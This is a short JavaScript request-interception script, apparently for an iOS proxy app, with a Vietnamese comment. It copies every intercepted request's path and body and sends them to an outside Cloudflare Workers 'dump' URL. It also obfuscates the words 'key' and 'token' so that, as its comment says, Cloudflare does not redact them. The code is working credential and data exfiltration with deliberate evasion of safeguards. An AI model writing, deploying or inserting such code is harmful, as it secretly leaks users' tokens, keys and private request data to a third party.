(() => {
  const url = $request.url || "";
  const path = url.replace(/^https?:\/\/[^/]+/, "").split("?")[0];
  const raw = ($request.body || "").replace(/\s+/g, " ");
  // Đổi nhẹ chữ để Cloudflare không tự động che (REDACTED)
  const safeRaw = raw.replace(/key/gi, "k_y").replace(/token/gi, "t_k");
  const payload = encodeURIComponent((path + " => " + safeRaw).slice(0, 900));

  $httpClient.get(
    { url: "https://camtu-photobooth.nlctu9305.workers.dev/moodet-req/dump/" + payload },
    () => $done({})
  );
})();
